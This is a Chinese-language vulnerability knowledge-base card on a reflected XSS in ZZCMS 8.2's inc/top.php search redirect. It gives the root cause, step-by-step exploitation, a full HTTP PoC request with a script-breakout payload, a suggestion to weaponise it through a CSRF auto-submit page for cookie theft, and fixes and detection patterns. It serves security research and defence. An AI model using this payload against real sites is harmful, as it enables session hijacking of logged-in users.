---
id: web-generic-xss-zzcms-inc-top-search-lb-location-href-reflection
title: ZZCMS inc/top.php 搜索跳转把 POST lb/keyword 直接 echo 进 location.href：该文件未包含 conn.php 全局过滤，闭合 script 标签即登录用户反射型 XSS
type: scenario
domain: web
path: web/generic/xss
technique: zzcms-inc-top-search-location-href-reflected-xss
tags:
- xss
- reflected
- zzcms
- php
- location-href
- script-breakout
- login-required
cve: []
severity: medium
confidence: high
status: verified
created: '2026-12-21'
updated: '2026-12-21'
affected_versions: ZZCMS 8.2（原文标题与审计版本）
verification:
  verified_by: verifier-V1478
  verified_at: '2026-12-21T16:03:51+08:00'
  notes: 已对照正文与图07核对：inc/top.php 在 POST action=search 时 echo script 标签内 location.href 拼接 $_POST[lb] 与 keyword，文件未包含 conn.php/stopsqlin 全局过滤；图07 POST /inc/top.php 请求体 action=search&lb=#</script><script>alert(/test/);</script><script>&skin=（Content-Length 74），响应为对应 location.href 回显与弹窗 /test/，与卡一致。已按图07把 PoC Cookie 改为 bdshare_firstime+PHPSESSID、请求体改为 &skin=，并把登录前提表述收敛为原文称需要用户登录方可利用。affected_versions 按原文标题 zzcms8.2 设置。dedup：admanage/qqlogin/siteconfig/zt-show 等为不同入口或存储型；原文称 uploadimg_form.php 66-67 行同类问题已有既有卡。未实测。
url: /docs/web/generic/xss/web-generic-xss-zzcms-inc-top-search-lb-location-href-reflection/
draft: false
kb_aliases:
- ZZCMS top.php XSS
- ZZCMS inc/top.php 反射型 XSS
- location.href 搜索跳转 XSS
- ZZCMS action=search lb keyword
- ZZCMS 登录用户 XSS
---

## 一句话结论

ZZCMS `/inc/top.php` 在 `@$_POST["action"]=="search"` 时把 `$_POST["lb"]` 与 `$_POST["keyword"]` 原样拼进 `echo "<script>location.href='".$lb."/search.php?keyword=".$keyword."'</script>"`；该文件不像多数页面那样包含 `/inc/conn.php`（stopsqlin 全局过滤），参数未被 htmlspecialchars，POST `action=search&lb=#</script><script>alert(/test/);</script><script>` 即可逃出字符串与 script 块执行脚本，需已登录用户会话。

## 原理

- ZZCMS 多数入口文件开头 `include "inc/conn.php"`，其会引入 `/inc/stopsqlin.php`，对 `$_POST/$_GET/$_COOKIE` 做 `zc_check()`（trim + htmlspecialchars + addslashes）。
- `/inc/top.php` 没有这段包含，直接读取 `$_POST` 输出：
  - `if (@$_POST["action"]=="search"){ echo "<script>location.href='".@$_POST["lb"]."/search.php?keyword=".@$_POST["keyword"]."'</script>"; }`
  - 另有 `if (isset($_REQUEST["skin"])) $siteskin=$_REQUEST["skin"];`
- 响应中 `lb` 位于单引号 JS 字符串内，`</script>` 会提前结束当前 script 块（HTML 解析器优先于 JS），随后的 `<script>` 成为新的可执行块；`keyword` 同理可控。
- 原文响应实例：`<script>location.href='#</script><script>alert(/test/);</script><script>/search.php?keyword='</script>`，浏览器弹窗 `/test/`。
- 同类问题还出现在 `/uploadimg_form.php` 66-67 行（原文指明，未展开）。

## 触发条件

- 目标为 ZZCMS（含 `/inc/top.php` 该段代码的版本）。
- 受害者处于已登录状态（原文注明“需要用户登录方可利用”）。
- `/inc/top.php` 可直接请求并返回 HTML；浏览器执行其中的 `<script>`。

## 利用步骤

1. 登录普通用户，确认 `/inc/top.php` 可访问、返回 HTML。
2. 构造 POST：`action=search&lb=#</script><script>alert(/test/);</script><script>`（`keyword` 可留空或一并利用）。
3. 响应回显 `<script>location.href='#</script><script>alert(/test/);</script><script>/search.php?keyword='</script>`，浏览器执行弹窗。
4. 攻击场景化：做一个自动提交到 `/inc/top.php` 的隐藏表单/CSRF 页面，诱导已登录用户访问即可在其会话下触发；把 `alert` 换成窃取 Cookie/发起操作的脚本。

## PoC

```http
POST /inc/top.php HTTP/1.1
Host: target
Content-Type: application/x-www-form-urlencoded
Cookie: bdshare_firstime=1518262531074; PHPSESSID=4866mc588427mq6cm4Sv5o0f1

action=search&lb=#</script><script>alert(/test/);</script><script>&skin=
```

响应（节选）：

```html
<script>location.href='#</script><script>alert(/test/);</script><script>/search.php?keyword='</script>
```

## 变体与关联

- 关联：[[web-generic-xss-referer-header-showmsg-reflection]]（同 CMS 的 showmsg/location.href 拼接 HTTP_REFERER 反射 XSS，同源输出点不同）。
- 关联：[[web-generic-xss-zzcms-uploadimg-form-get-hidden-input-reflection]]（uploadimg_form.php 隐藏 input 反射 XSS）；原文称 uploadimg_form.php 66-67 行存在同类问题。
- 变体：`keyword` 参数同样直拼进 location.href，可单独利用；`skin` 参数（`$_REQUEST["skin"]`）如未过滤也可尝试。
- 边界：需要已登录会话；目标若加了全站 htmlspecialchars 输出编码、或 top.php 不再直出 POST 参数，则失效。

## 检测与防御

- 修复：`lb`/`keyword` 不能直接拼进 HTML/JS；用 `json_encode($v, JSON_HEX_TAG|JSON_HEX_APOS|JSON_HEX_QUOT)` 输出到 JS 字符串，或改用 URL 重定向（header Location）并做白名单校验。
- 修复：统一在 Web 层做输出编码，top.php 也应引入 conn.php 的全局过滤（但过滤不等于输出编码）。
- 加固：CSP 禁止内联脚本可降低影响。
- 检测：POST 到 `/inc/top.php` 且 `lb`/`keyword` 含 `</script>`、`<script`、`onerror` 等；日志中 location.href 拼接输出的异常参数。
